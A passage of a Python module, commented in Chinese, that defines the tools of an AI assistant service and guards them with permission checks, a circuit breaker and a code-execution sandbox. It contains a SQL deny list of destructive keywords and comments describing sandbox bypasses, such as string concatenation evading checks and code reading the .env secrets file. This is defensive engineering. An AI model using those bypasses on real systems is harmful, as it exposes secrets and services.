"""
工具服务：定义 AI 可调用的工具，并提供执行逻辑
支持：内置工具 + Skill 技能 + MCP 服务器
"""
import json
import logging
import subprocess
import sys
import os
import re
import tempfile
import threading
import time
from collections import defaultdict
from dataclasses import replace
from datetime import datetime
from concurrent.futures import ThreadPoolExecutor, TimeoutError as FuturesTimeoutError
from flask import current_app

from app.services import mcp_service

logger = logging.getLogger(__name__)

# ========== Skill 和 MCP 全局实例 ==========
_skill_loader = None
_mcp_manager = None

# ========== 工具熔断器 ==========
# 记录每个工具的失败次数，超过阈值后熔断
_tool_failure_counts = defaultdict(int)
_tool_last_failure_time = defaultdict(float)
CIRCUIT_BREAKER_THRESHOLD = 5       # 连续失败 N 次后熔断
CIRCUIT_BREAKER_RESET_SECONDS = 60   # 熔断后 60 秒内不再调用
TOOL_TIMEOUT_SECONDS = 30            # 单次工具执行超时时间

# 安全策略主动拒绝的标记键。
#
# ⚠️ 为什么需要它：execute_tool 用 `'"error"' in result` 判定失败并计入熔断器，
# 这个判据无法区分「工具坏了」和「工具按策略拒绝了非法请求」。后者不该算失败——
# 否则反复请求 `.env` 就能把 read_code_file 熔断 60 秒，期间用户读任何正常
# 代码都失败，等于把安全防护变成了 DoS 开关（攻击成本仅为 5 次调用）。
# 带此标记的返回视为「策略生效」，计入成功。
POLICY_DENIED_MARKER = "policy_denied"


def _get_skill_loader():
    """获取 Skill Loader 单例"""
    global _skill_loader
    if _skill_loader is None:
        from app.skills.loader import SkillLoader
        _skill_loader = SkillLoader(skills_dir="skills")
    return _skill_loader


def _get_mcp_manager():
    """获取 MCP Client Manager 单例"""
    global _mcp_manager
    if _mcp_manager is None:
        from app.mcp.client_manager import MCPClientManager
        _mcp_manager = MCPClientManager()
    return _mcp_manager


def get_skill_loader():
    """公开接口：获取 Skill Loader"""
    return _get_skill_loader()


def get_mcp_manager():
    """公开接口：获取 MCP Manager"""
    return _get_mcp_manager()


def _build_tools_list(user_id=None):
    """根据配置动态构建工具列表"""
    tools = [
        {
            "type": "function",
            "function": {
                "name": "get_current_time",
                "description": "获取当前日期和时间",
                "parameters": {"type": "object", "properties": {}, "required": []}
            }
        }
    ]

    # 知识库检索（按配置决定是否启用）
    if current_app.config.get("KNOWLEDGE_SEARCH_ENABLED", False):
        tools.append({
            "type": "function",
            "function": {
                "name": "knowledge_search",
                "description": "从知识库中检索与用户问题相关的文档内容。当用户的问题可能涉及已上传的文档资料时使用此工具。",
                "parameters": {
                    "type": "object",
                    "properties": {
                        "query": {
                            "type": "string",
                            "description": "用于在知识库中检索的查询内容，应该是用户问题的核心关键词或摘要"
                        }
                    },
                    "required": ["query"]
                }
            }
        })

    # 代码库搜索（按配置决定是否启用）
    if current_app.config.get("CODE_INDEX_ENABLED", False):
        # 动态获取当前用户有权限访问的已索引仓库列表
        try:
            from app.services.code_index_service import list_indexed_repos
            indexed_repos = list_indexed_repos(user_id=user_id)
        except Exception:
            indexed_repos = []
        
        repo_list_str = "、".join(indexed_repos) if indexed_repos else "暂无已索引仓库"
        
        tools.append({
            "type": "function",
            "function": {
                "name": "search_code",
                "description": f"在已索引的代码库中搜索相关代码片段。当用户的问题涉及代码结构、函数实现、文件内容、类定义、API 接口等代码相关问题时使用此工具。当前已索引的代码库：{repo_list_str}。请根据用户提到的项目名称选择对应的 repo 参数。",
                "parameters": {
                    "type": "object",
                    "properties": {
                        "query": {
                            "type": "string",
                            "description": "搜索查询，描述你要查找的代码内容，例如 '用户登录验证逻辑' 或 '数据库连接配置'"
                        },
                        "repo": {
                            "type": "string",
                            "description": f"要搜索的仓库名称。当前可选：{repo_list_str}。当用户提到某个项目名时，应传入对应的仓库名。"
                        }
                    },
                    "required": ["query"]
                }
            }
        })

    # 网络搜索（按配置决定是否启用）
    if current_app.config.get("WEB_SEARCH_ENABLED", False):
        tools.append({
            "type": "function",
            "function": {
                "name": "web_search",
                "description": "搜索网页信息，获取最新数据和资讯",
                "parameters": {
                    "type": "object",
                    "properties": {
                        "query": {
                            "type": "string",
                            "description": "搜索关键词"
                        }
                    },
                    "required": ["query"]
                }
            }
        })

    # 代码执行（按配置决定是否启用）
    if current_app.config.get("CODE_EXEC_ENABLED", True):
        tools.append({
            "type": "function",
            "function": {
                "name": "execute_code",
                "description": "执行 Python 代码并返回输出结果。可用于数据分析、文本处理、计算等任务。代码会在安全沙箱中运行，超时时间为10秒。",
                "parameters": {
                    "type": "object",
                    "properties": {
                        "code": {
                            "type": "string",
                            "description": "要执行的 Python 代码"
                        }
                    },
                    "required": ["code"]
                }
            }
        })

    # 数据库查询（始终可用，但内部做了安全检查和表级访问控制）
    tools.append({
        "type": "function",
        "function": {
            "name": "query_database",
            "description": "执行 SQL 查询（只读 SELECT）。可用于查询项目数据库中的数据。仅允许 SELECT 语句。",
            "parameters": {
                "type": "object",
                "properties": {
                    "sql": {
                        "type": "string",
                        "description": "SQL 查询语句（仅支持 SELECT）"
                    }
                },
                "required": ["sql"]
            }
        }
    })

    # 文件操作（始终可用）
    tools.append({
        "type": "function",
        "function": {
            "name": "read_file",
            "description": "读取知识库中的文件内容。需要提供文件名（不是路径）。",
            "parameters": {
                "type": "object",
                "properties": {
                    "filename": {
                        "type": "string",
                        "description": "知识库中的文件名"
                    }
                },
                "required": ["filename"]
            }
        }
    })

    # 代码编辑工具（用户有已索引代码库时自动启用）
    allowed_paths = _get_allowed_paths(user_id)
    if allowed_paths:
        repo_list_str = "、".join([os.path.basename(p) for p in allowed_paths])
        tools.extend([
            {
                "type": "function",
                "function": {
                    "name": "list_dir",
                    "description": f"列出目录内容，查看项目结构。路径必须在用户已索引的代码库内。当前可用代码库：{repo_list_str}",
                    "parameters": {
                        "type": "object",
                        "properties": {
                            "path": {
                                "type": "string",
                                "description": "目录的绝对路径"
                            }
                        },
                        "required": ["path"]
                    }
                }
            },
            {
                "type": "function",
                "function": {
                    "name": "read_code_file",
                    "description": "读取代码文件的完整内容。用于查看当前文件内容，以便后续编辑。",
                    "parameters": {
                        "type": "object",
                        "properties": {
                            "path": {
                                "type": "string",
                                "description": "文件的绝对路径"
                            }
                        },
                        "required": ["path"]
                    }
                }
            },
            {
                "type": "function",
                "function": {
                    "name": "write_file",
                    "description": f"创建或覆盖写入文件。路径必须在用户已索引的代码库内。当前可用代码库：{repo_list_str}",
                    "parameters": {
                        "type": "object",
                        "properties": {
                            "path": {
                                "type": "string",
                                "description": "文件的绝对路径"
                            },
                            "content": {
                                "type": "string",
                                "description": "要写入的文件内容"
                            }
                        },
                        "required": ["path", "content"]
                    }
                }
            },
            {
                "type": "function",
                "function": {
                    "name": "edit_file",
                    "description": "局部编辑文件中的指定文本片段。使用 old_text 匹配原文，new_text 替换为目标内容。",
                    "parameters": {
                        "type": "object",
                        "properties": {
                            "path": {
                                "type": "string",
                                "description": "文件的绝对路径"
                            },
                            "old_text": {
                                "type": "string",
                                "description": "要替换的原始文本片段（精确匹配）"
                            },
                            "new_text": {
                                "type": "string",
                                "description": "替换后的新文本"
                            }
                        },
                        "required": ["path", "old_text", "new_text"]
                    }
                }
            },
            {
                "type": "function",
                "function": {
                    "name": "run_shell",
                    "description": "在指定工作目录下执行 shell 命令。可用于 git 操作、编译构建等。超时时间 30 秒。",
                    "parameters": {
                        "type": "object",
                        "properties": {
                            "command": {
                                "type": "string",
                                "description": "要执行的 shell 命令"
                            },
                            "working_dir": {
                                "type": "string",
                                "description": "命令执行的工作目录（必须在已索引的代码库内）"
                            }
                        },
                        "required": ["command", "working_dir"]
                    }
                }
            }
        ])

    return tools


def get_tools(user_id=None):
    """
    获取工具列表（整合内置工具 + Skill + MCP）
    
    Args:
        user_id: 用户ID（用于代码索引等用户相关工具）
    
    Returns:
        List[Dict]: 工具定义列表
    """
    tools = []
    
    # 1. 添加内置工具
    builtin_tools = _build_tools_list(user_id)
    tools.extend(builtin_tools)
    
    # 2. 添加 Skill 工具（如果启用）
    if current_app.config.get('SKILLS_ENABLED', True):
        try:
            skill_loader = _get_skill_loader()
            skill_tools = skill_loader.get_all_tools()
            tools.extend(skill_tools)
            logger.debug(f"Added {len(skill_tools)} tools from skills")
        except Exception as e:
            logger.error(f"Failed to load skill tools: {e}", exc_info=True)
    
    # 3. 添加 MCP 工具（如果启用）
    #
    # ⚠️ 必须按用户可见性过滤：MCPClientManager.servers 以 name 为全局键，
    # 不含归属信息。不过滤会把用户 A 的定制服务器工具暴露给用户 B。
    #
    # 注意：此处只列出「已连接」的服务器工具，绝不触发连接 ——
    # get_tools 在每轮 LLM 调用前都会执行，若在此尝试连接不可用的服务器，
    # 每轮都会阻塞最长 30 秒（connect 超时），导致聊天卡死。
    # 连接发生在：启动时批量连接 / add 接口 / reconnect 接口。
    if current_app.config.get('MCP_ENABLED', False):
        try:
            mcp_manager = _get_mcp_manager()
            allowed = mcp_service.visible_server_names(user_id)
            mcp_tools = mcp_manager.get_all_tools(allowed_servers=allowed)
            tools.extend(mcp_tools)
            logger.debug(f"Added {len(mcp_tools)} tools from MCP servers "
                         f"(visible: {allowed}, user_id={user_id})")
        except Exception as e:
            logger.error(f"Failed to load MCP tools: {e}", exc_info=True)
    
    logger.debug(f"Total tools available: {len(tools)} (builtin: {len(builtin_tools)})")
    return tools


# 危险工具列表：这些工具执行前需要用户确认
DANGEROUS_TOOLS = {
    "execute_code": "执行代码可能影响系统安全",
    "query_database": "数据库查询可能访问敏感数据",
    "web_search": "网络搜索可能获取不当内容",
    "write_file": "写入文件可能修改代码或数据",
    "edit_file": "编辑文件可能修改代码",
    "run_shell": "执行 shell 命令可能影响系统安全",
}


def is_dangerous_tool(tool_name):
    """检查工具是否属于危险操作"""
    return tool_name in DANGEROUS_TOOLS


def get_dangerous_tool_reason(tool_name):
    """获取危险工具的确认原因"""
    return DANGEROUS_TOOLS.get(tool_name, "该操作可能存在风险")


def _check_circuit_breaker(name):
    """检查工具是否被熔断"""
    if _tool_failure_counts[name] >= CIRCUIT_BREAKER_THRESHOLD:
        elapsed = time.time() - _tool_last_failure_time[name]
        if elapsed < CIRCUIT_BREAKER_RESET_SECONDS:
            return True  # 已熔断，拒绝调用
        else:
            # 熔断时间已过，重置计数
            _tool_failure_counts[name] = 0
    return False


def _record_tool_result(name, success):
    """记录工具执行结果，更新熔断器状态"""
    if success:
        _tool_failure_counts[name] = 0
    else:
        _tool_failure_counts[name] += 1
        _tool_last_failure_time[name] = time.time()
        if _tool_failure_counts[name] >= CIRCUIT_BREAKER_THRESHOLD:
            logger.warning(f"工具 '{name}' 已熔断（连续失败 {_tool_failure_counts[name]} 次），{CIRCUIT_BREAKER_RESET_SECONDS}秒内不再调用")


def _execute_with_timeout(func, timeout=TOOL_TIMEOUT_SECONDS):
    """在独立线程中执行函数，超时返回 None"""
    from flask import current_app
    
    # 捕获当前应用上下文，传递到线程中
    app_context = current_app._get_current_object().app_context()
    
    def wrapped_func():
        with app_context:
            return func()
    
    executor = ThreadPoolExecutor(max_workers=1)
    future = executor.submit(wrapped_func)
    try:
        result = future.result(timeout=timeout)
        executor.shutdown(wait=False)
        return result
    except FuturesTimeoutError:
        executor.shutdown(wait=False)
        return None  # 调用方根据 None 判断超时
    except Exception as e:
        executor.shutdown(wait=False)
        raise e


def execute_tool(name, arguments, user_id=None):
    """
    执行工具调用（支持内置工具 + Skill + MCP）
    包含超时控制和熔断机制。
    
    工具名称格式：
    - 内置工具：get_current_time, calculate, web_search 等
    - Skill 工具：skill_name__tool_name（如 weather__get_current_weather）
    - MCP 工具：server_name__tool_name（如 github__create_issue）
    """
    args = json.loads(arguments) if isinstance(arguments, str) else arguments

    # 熔断检查
    if _check_circuit_breaker(name):
        return json.dumps({
            "error": f"工具 '{name}' 因连续失败已被熔断，请稍后重试"
        }, ensure_ascii=False)

    # 确保 session 干净
    try:
        from app.extensions import db
        if db.session.is_active:
            db.session.rollback()
    except Exception:
        pass

    def _do_execute():
        """实际执行工具的内部函数（在超时线程中运行）"""
        try:
            # 检查是否是带前缀的工具（格式：prefix__tool_name）
            # 前缀可能是 MCP 服务器名或 Skill 名
            if '__' in name:
                prefix, tool_name = name.split('__', 1)
                
                # 优先检查是否是 MCP 工具（前缀匹配已连接的 MCP 服务器）
                mcp_manager = _get_mcp_manager()
                if mcp_manager and prefix in mcp_manager.servers:
                    # ⚠️ 权限校验：必须确认当前用户有权调用该服务器。
                    # 仅靠 get_tools() 隐藏工具列表不够 —— 用户可以直接构造
                    # 工具名（如 myserver__read_file）绕过 UI 调用他人的定制服务器。
                    # fail-closed：数据库中查不到归属则拒绝。
                    if not mcp_service.is_visible_to(prefix, user_id):
                        logger.warning(
                            f"拒绝 MCP 工具调用: user_id={user_id} 无权访问服务器 '{prefix}' "
                            f"(tool={name})"
                        )
                        return json.dumps({
                            "error": f"无权访问 MCP 服务器 '{prefix}'"
                        }, ensure_ascii=False)

                    logger.info(f"Executing MCP tool: {name}")
                    try:
                        return mcp_manager.execute_tool_sync(name, args)
                    except Exception as e:
                        logger.error(f"MCP tool execution failed: {e}", exc_info=True)
                        return json.dumps({"error": f"MCP 工具执行失败: {str(e)}"}, ensure_ascii=False)
                
                # 否则尝试 Skill 工具
                logger.info(f"Executing skill tool: {prefix}.{tool_name}")
                try:
                    skill_loader = _get_skill_loader()
                    return skill_loader.execute_tool(tool_name, args, prefix)
                except Exception as e:
                    logger.error(f"Skill tool execution failed: {e}", exc_info=True)
                    return json.dumps({"error": f"技能工具执行失败: {str(e)}"}, ensure_ascii=False)
            
            # 否则执行内置工具
            else:
                return _dispatch_tool(name, args, user_id=user_id)
                
        except Exception as e:
            try:
                from app.extensions import db
                db.session.rollback()
            except Exception:
                pass
            logger.error(f"工具 '{name}' 执行异常: {e}", exc_info=True)
            return json.dumps({"error": "工具执行失败，请稍后重试", "results": []}, ensure_ascii=False)

    # 带超时执行
    result = _execute_with_timeout(_do_execute)
    
    if result is None:
        # 超时
        _record_tool_result(name, success=False)
        return json.dumps({
            "error": f"工具 '{name}' 执行超时（{TOOL_TIMEOUT_SECONDS}秒），已终止"
        }, ensure_ascii=False)
    
    # 检查结果是否包含错误
    is_error = isinstance(result, str) and '"error"' in result
    # 安全策略主动拒绝不计入熔断（见 POLICY_DENIED_MARKER 说明）
    policy_denied = (
        isinstance(result, str) and f'"{POLICY_DENIED_MARKER}"' in result
    )
    _record_tool_result(name, success=(not is_error) or policy_denied)
    
    return result


def _dispatch_tool(name, args, user_id=None):
    """工具分发"""
    if name == "get_current_time":
        return json.dumps({"time": datetime.now().strftime("%Y-%m-%d %H:%M:%S")})

    if name == "web_search":
        return _exec_web_search(args)

    if name == "search_code":
        return _exec_search_code(args, user_id=user_id)

    if name == "knowledge_search":
        return _exec_knowledge_search(args, user_id=user_id)

    if name == "execute_code":
        return _exec_code(args)

    if name == "query_database":
        return _exec_query_database(args)

    if name == "read_file":
        return _exec_read_file(args, user_id=user_id)

    if name == "write_file":
        return _exec_write_file(args, user_id)

    if name == "edit_file":
        return _exec_edit_file(args, user_id)

    if name == "run_shell":
        return _exec_run_shell(args, user_id)

    if name == "list_dir":
        return _exec_list_dir(args, user_id)

    if name == "read_code_file":
        return _exec_read_code_file(args, user_id)

    return json.dumps({"error": f"未知工具: {name}"}, ensure_ascii=False)


# ============================================================
# 工具实现
# ============================================================

def _exec_search_code(args, user_id=None):
    """代码库向量搜索"""
    from app.services.code_index_service import search_code
    
    query = args.get("query", "")
    if not query:
        return json.dumps({"error": "搜索查询不能为空"}, ensure_ascii=False)
    
    repo = args.get("repo", None)
    
    try:
        results = search_code(query, repo_name=repo, user_id=user_id)
        
        if not results:
            return json.dumps({"message": "代码库中未找到相关内容", "results": []})
        
        formatted = [
            {
                "file_path": r["file_path"],
                "file_name": r["file_name"],
                "file_type": r["file_type"],
                "content": r["content"][:1500],  # 限制每个片段长度
                "score": round(r["score"], 3),
            }
            for r in results
        ]
        
        return json.dumps({"results": formatted, "total": len(formatted)}, ensure_ascii=False)
    except Exception as e:
        logger.warning(f"代码搜索失败: {e}")
        return json.dumps({"message": "代码库搜索服务暂时不可用", "results": []})


def _exec_web_search(args):
    """网络搜索（多源支持：Tavily/Bing/DuckDuckGo，自动降级）"""
    if not current_app.config.get("WEB_SEARCH_ENABLED", False):
        return json.dumps({"message": "网络搜索未启用", "results": []})

    query = args.get("query", "")
    if not query:
        return json.dumps({"error": "搜索关键词不能为空"}, ensure_ascii=False)

    max_results = current_app.config.get("SEARCH_MAX_RESULTS", 5)
    provider = current_app.config.get("WEB_SEARCH_PROVIDER", "duckduckgo")
    tavily_api_key = current_app.config.get("TAVILY_API_KEY", "")

    # 优先级：Tavily（配了 key）→ Bing（国内默认）→ DuckDuckGo（兜底）
    if tavily_api_key:
        result = _tavily_search(query, tavily_api_key, max_results)
        if "失败" not in result and "未找到" not in result:
            return result

    # 国内默认用 Bing（DuckDuckGo 被墙）
    result = _bing_search(query, max_results)
    if "失败" not in result and "未找到" not in result:
        return result

    # Bing 失败兜底试 DuckDuckGo
    return _ddg_search(query, max_results)


def _tavily_search(query: str, api_key: str, max_results: int) -> str:
    """Tavily 搜索（最稳定，需要 API key，免费 1000 次/月）"""
    try:
        from tavily import TavilyClient
    except ImportError:
        return "错误：未安装 tavily-python，请执行：pip install tavily-python"

    try:
        client = TavilyClient(api_key=api_key)
        response = client.search(query, max_results=max_results)
    except Exception as e:
        logger.warning(f"Tavily 搜索失败：{e}")
        return "网络搜索暂时不可用，请稍后重试"

    results = response.get("results", [])
    if not results:
        return "未找到相关结果，建议换关键词重试。"

    formatted = []
    for i, r in enumerate(results, 1):
        formatted.append({
            "title": r.get("title", ""),
            "snippet": r.get("content", ""),
            "url": r.get("url", ""),
        })

    return json.dumps({"results": formatted}, ensure_ascii=False)


def _bing_search(query: str, max_results: int) -> str:
    """Bing 中国搜索（免费，无需 key，国内可用）"""
    try:
        import requests
        from lxml import html
    except ImportError:
        return "错误：未安装 requests 或 lxml，请执行：pip install requests lxml"

    try:
        resp = requests.get(
            "https://cn.bing.com/search",
            params={"q": query, "count": max_results * 2},
            headers={
                "User-Agent": (
                    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) "
                    "AppleWebKit/537.36 (KHTML, like Gecko) "
                    "Chrome/120.0.0.0 Safari/537.36"
                ),
                "Accept-Language": "zh-CN,zh;q=0.9,en;q=0.8",
            },
            timeout=10,
        )
        resp.raise_for_status()
        tree = html.fromstring(resp.text)
        results = []
        for li in tree.xpath('//li[@class="b_algo"]')[:max_results]:
            title_a = li.xpath(".//h2/a")
            if not title_a:
                continue
            title = title_a[0].text_content().strip()
            link = title_a[0].get("href", "")
            snippet_nodes = li.xpath(
                './/div[contains(@class,"b_caption")]//p//text()'
            )
            body = " ".join(
                s.strip() for s in snippet_nodes if s.strip()
            )
            results.append({
                "title": title,
                "snippet": body,
                "url": link,
            })

        if not results:
            return "未找到相关结果，建议换关键词重试。"

        return json.dumps({"results": results}, ensure_ascii=False)
    except Exception as e:
        logger.warning(f"Bing 搜索失败：{e}")
        return "网络搜索暂时不可用，请稍后重试"


def _ddg_search(query: str, max_results: int) -> str:
    """DuckDuckGo 免费搜索（国内通常不可用，仅作兜底）"""
    try:
        from duckduckgo_search import DDGS
    except ImportError:
        return "错误：未安装 duckduckgo-search，请执行：pip install duckduckgo-search"

    try:
        with DDGS() as ddgs:
            results = list(ddgs.text(query, max_results=max_results))
    except Exception as e:
        logger.warning(f"DuckDuckGo 搜索失败（国内通常被墙）：{e}")
        return f"DuckDuckGo 搜索失败（国内通常被墙）：{e}\n建议配置 TAVILY_API_KEY 使用更稳定的搜索。"

    if not results:
        return "未找到相关结果，建议换关键词重试。"

    formatted = []
    for r in results:
        formatted.append({
            "title": r.get("title", ""),
            "snippet": r.get("body", ""),
            "url": r.get("href", ""),
        })

    return json.dumps({"results": formatted}, ensure_ascii=False)


def _exec_knowledge_search(args, user_id=None):
    """知识库检索"""
    if not current_app.config.get("KNOWLEDGE_SEARCH_ENABLED", False):
        return json.dumps({"message": "知识库查询功能未启用", "results": []})
    try:
        from app.services.rag_service import search
        results = search(args["query"], user_id=user_id)
        if not results:
            return json.dumps({"message": "知识库中未找到相关内容", "results": []})
        formatted = [
            {"source": r["filename"], "content": r["content"]}
            for r in results
        ]
        return json.dumps({"results": formatted}, ensure_ascii=False)
    except Exception as e:
        # 知识库查询失败时回滚，防止污染后续操作
        try:
            from app.extensions import db
            db.session.rollback()
        except Exception:
            pass
        logger.warning(f"知识库搜索失败: {e}")
        return json.dumps({"message": "知识库搜索服务暂时不可用", "results": []})


def _get_sandbox_limits():
    """从 Flask config 组装沙箱限制。

    单独抽出来是因为 execute_code 和 run_shell 都要用，且两处必须一致 ——
    否则会出现"代码执行被限住、shell 却没限"的口子。

    ⚠️ timeout 必须**严格小于**外层 _execute_with_timeout 的 TOOL_TIMEOUT_SECONDS。
    分层超时的基本原则：内层先超时，才能把结构化结果（已杀进程、已截断输出）
    交回给调用方。若两者相等甚至更大，外层会先返回 None，沙箱的 killpg
    与错误原因全部丢失，调用方只能看到笼统的"工具执行超时"。
    这里自动 clamp 而不依赖人工把配置配对 —— 配置项一多，人工必然配错。
    """
    from app.services.sandbox import SandboxLimits

    # 留 5s 余量给 killpg + 二次 communicate 收尾（见 sandbox.run_sandboxed）
    hard_cap = max(5.0, TOOL_TIMEOUT_SECONDS - 5)
    configured = float(current_app.config.get("SANDBOX_TIMEOUT", 30))
    timeout = min(configured, hard_cap)
    if timeout != configured:
        logger.info(
            "SANDBOX_TIMEOUT=%.0fs 超过外层上限，已收敛为 %.0fs"
            "（必须小于 TOOL_TIMEOUT_SECONDS=%ds，否则外层先超时、沙箱结果丢失）",
            configured, timeout, TOOL_TIMEOUT_SECONDS,
        )

    return SandboxLimits(
        cpu_seconds=current_app.config.get("SANDBOX_CPU_SECONDS", 10),
        fsize_kb=current_app.config.get("SANDBOX_FSIZE_KB", 20 * 1024),
        nofile=current_app.config.get("SANDBOX_NOFILE", 256),
        timeout=timeout,
        output_limit=current_app.config.get("SANDBOX_OUTPUT_LIMIT", 4000),
    )


def _exec_code(args):
    """Python 代码执行（沙箱化）

    安全模型（详见 app/services/sandbox.py 的模块 docstring）：
      1. **env 白名单** —— 这是堵死密钥泄露的核心。子进程只继承
         PATH/LANG/HOME/TMPDIR 等少数变量，密钥不进子进程环境；
         即便代码绕过 AST 校验，`os.environ` 里也读不到密钥。
      2. **rlimit** —— CPU（治死循环）、FSIZE（治写爆磁盘）、NOFILE。
         用 `ulimit + exec "$@"` 包装而非 preexec_fn：后者在多线程进程中
         有死锁风险（CPython 文档明确警告），本项目正好有 MCP 事件循环线程。
      3. **进程组隔离** —— start_new_session + 超时 killpg，不留孤儿进程。
      4. **AST 校验** —— 替代原来的子串黑名单（旧黑名单连 `os.environ`
         都不含，且 `'sys'+'tem'` 这类拼接可绕过 getattr 检查）。

    ⚠️ 仍非绝对隔离：macOS 上 RLIMIT_AS/DATA 无效（setrlimit 直接抛
       ValueError），内存限不住；也没做文件系统与网络隔离。真正硬隔离需上
       容器，本项目当前未采用。AST 校验只是纵深防御的一层。
    """
    if not current_app.config.get("CODE_EXEC_ENABLED", True):
        return json.dumps({"error": "代码执行未启用"}, ensure_ascii=False)

    code = args.get("code", "")
    if not code.strip():
        return json.dumps({"error": "代码不能为空"}, ensure_ascii=False)

    from app.services.sandbox import (
        build_safe_env, run_sandboxed, validate_python_code,
    )

    # 沙箱关闭时退回旧行为，仅便于排障；生产必须开启
    sandbox_on = current_app.config.get("SANDBOX_ENABLED", True)

    if sandbox_on:
        ok, reason = validate_python_code(code)
        if not ok:
            logger.warning("execute_code 被沙箱拒绝: %s", reason)
            return json.dumps(
                {"error": f"代码未通过安全检查：{reason}"}, ensure_ascii=False
            )

    tmp_path = None
    tmp_dir = None
    try:
        # ⚠️ 工作目录隔离：沙箱开启时，把脚本写进一个独立临时空目录并以此为 cwd。
        #
        # 为什么必要：run_sandboxed 不传 cwd 时子进程继承 Flask 进程的工作目录，
        # 也就是项目根目录 —— 而 `.env`（含全部密钥）恰好在那里。此时
        # env 白名单形同虚设：密钥虽然不在环境变量里，但磁盘上的 .env 是普通文件，
        # 代码读它即可。AST 校验只能算软防线（能绕过的写法很多），所以必须从
        # 「文件不在手边」这一层兜住。
        #
        # 仅在 sandbox_on 时启用：SANDBOX_ENABLED=false 是排障用的退回旧行为模式，
        # 那时应保留原有语义，不改变用户代码能访问的路径。
        if sandbox_on:
            tmp_dir = tempfile.mkdtemp(prefix="exec_code_")
        else:
            tmp_dir = None

        with tempfile.NamedTemporaryFile(
            mode="w", suffix=".py", delete=False, encoding="utf-8",
            dir=tmp_dir,
        ) as tmp:
            tmp.write(code)
            tmp_path = tmp.name

        limits = _get_sandbox_limits()
        # 兼容：未开启沙箱时沿用 CODE_EXEC_TIMEOUT，避免行为突变。
        # SandboxLimits 是 frozen dataclass，只能用 dataclasses.replace 派生新实例。
        if not sandbox_on:
            limits = replace(
                limits, timeout=current_app.config.get("CODE_EXEC_TIMEOUT", 10)
            )

        result = run_sandboxed(
            [sys.executable, tmp_path],
            limits=limits,
            env=build_safe_env() if sandbox_on else None,
            cwd=tmp_dir,
        )

        if result["timed_out"]:
            return json.dumps(
                {"error": result["error"] or "代码执行超时"}, ensure_ascii=False
            )
        if result["error"]:
            return json.dumps({"error": result["error"]}, ensure_ascii=False)

        return json.dumps({
            "stdout": result["stdout"],
            "stderr": result["stderr"],
            "returncode": result["returncode"],
        }, ensure_ascii=False)

    except Exception as e:
        logger.warning(f"代码执行失败: {e}")
        return json.dumps(
            {"error": "代码执行出错", "output": "执行失败，请检查代码语法"},
            ensure_ascii=False,
        )
    finally:
        # 临时文件必须清理：放 finally 是因为旧实现只在成功路径 unlink，
        # 异常时会把用户代码留在磁盘上（既是垃圾也是信息泄露面）。
        if tmp_path and os.path.exists(tmp_path):
            try:
                os.unlink(tmp_path)
            except OSError as e:
                logger.warning("清理临时脚本失败 %s: %s", tmp_path, e)

        # 隔离目录也要清掉：用户代码可能在 cwd 里又写了文件，
        # 所以不能用 os.rmdir（非空会 ENOTEMPTY），只能递归删除。
        # ⚠️ 递归删除必须带前置约束，否则一旦 tmp_dir 被意外赋值成别的路径
        #    后果不可逆：这里要求它确实位于系统临时目录之下，且 basename
        #    以本函数的 mkdtemp 前缀开头，两个条件同时满足才删。
        if tmp_dir:
            try:
                import shutil
                real_tmp = os.path.realpath(tmp_dir)
                sys_tmp = os.path.realpath(tempfile.gettempdir())
                name_ok = os.path.basename(real_tmp).startswith("exec_code_")
                under_tmp = (real_tmp == sys_tmp
                             or real_tmp.startswith(sys_tmp + os.sep))
                if under_tmp and name_ok and os.path.isdir(real_tmp):
                    shutil.rmtree(real_tmp, ignore_errors=True)
                else:
                    logger.warning(
                        "跳过清理隔离目录（不满足临时目录前置条件）: %s", tmp_dir)
            except OSError as e:
                logger.warning("清理隔离目录失败 %s: %s", tmp_dir, e)


def _exec_query_database(args):
    """数据库查询（只读 SELECT，带表级访问控制）"""
    sql = args.get("sql", "").strip()
    if not sql:
        return json.dumps({"error": "SQL 语句不能为空"}, ensure_ascii=False)

    # 安全检查：只允许 SELECT
    sql_upper = sql.upper().strip()
    if not sql_upper.startswith("SELECT"):
        return json.dumps({"error": "仅允许 SELECT 查询"}, ensure_ascii=False)

    forbidden_keywords = ["INSERT", "UPDATE", "DELETE", "DROP", "ALTER", "CREATE", "TRUNCATE", "EXEC", "GRANT", "REVOKE"]
    for kw in forbidden_keywords:
        if kw in sql_upper.split():
            return json.dumps({"error": f"SQL 包含禁止操作: {kw}"}, ensure_ascii=False)

    # 表级访问控制：当代码库查询关闭时，禁止查询代码库相关的表
    if not current_app.config.get("CODE_INDEX_ENABLED", False):
        code_index_tables = [
            "data_code_",      # 代码索引向量表前缀 (data_code_summaries_*, data_code_chunks_*)
            "code_repositories",  # 代码仓库配置表
            "indexed_files",      # 文件索引记录表
        ]
        sql_lower = sql.lower()
        for table_prefix in code_index_tables:
            if table_prefix in sql_lower:
                return json.dumps({"error": f"代码库查询功能已关闭，不允许访问 {table_prefix}* 相关表"}, ensure_ascii=False)

    # 表级访问控制：当知识库查询关闭时，禁止查询知识库相关的表
    if not current_app.config.get("KNOWLEDGE_SEARCH_ENABLED", False):
        knowledge_tables = [
            "documents",         # 知识库文档表
            "document_chunks",   # 文档分块表
        ]
        sql_lower = sql.lower()
        for table_name in knowledge_tables:
            # 匹配表名（防止子串匹配，如 "my_documents" 不应被误判）
            if re.search(rf'\b{table_name}\b', sql_lower):
                return json.dumps({"error": f"知识库查询功能已关闭，不允许访问 {table_name} 表"}, ensure_ascii=False)

    try:
        from app.extensions import db
        result = db.session.execute(db.text(sql))
        columns = list(result.keys())
        rows = [dict(zip(columns, row)) for row in result.fetchall()]
        return json.dumps({
            "columns": columns,
            "rows": rows[:50],  # 最多返回 50 行
            "total": len(rows),
        }, ensure_ascii=False, default=str)
    except Exception as e:
        # 查询失败时必须 rollback，否则后续所有 SQLAlchemy 操作都会报 InFailedSqlTransaction
        from app.extensions import db
        db.session.rollback()
        return json.dumps({"error": f"查询失败: {str(e)}"}, ensure_ascii=False)


def _exec_read_file(args, user_id=None):
    """读取知识库中的文件"""
    filename = args.get("filename", "")
    if not filename:
        return json.dumps({"error": "文件名不能为空"}, ensure_ascii=False)

    # 安全检查：防止路径遍历
    if ".." in filename or "/" in filename or "\\" in filename:
        return json.dumps({"error": "无效的文件名"}, ensure_ascii=False)

    # 数据访问层权限控制：知识库查询关闭时，禁止通过 read_file 读取知识库文档
    if not current_app.config.get("KNOWLEDGE_SEARCH_ENABLED", False):
        return json.dumps({"error": "知识库查询功能未启用，无法读取知识库文件"}, ensure_ascii=False)

    # ⚠️ fail-closed 归属校验：user_id 为空时拒绝。
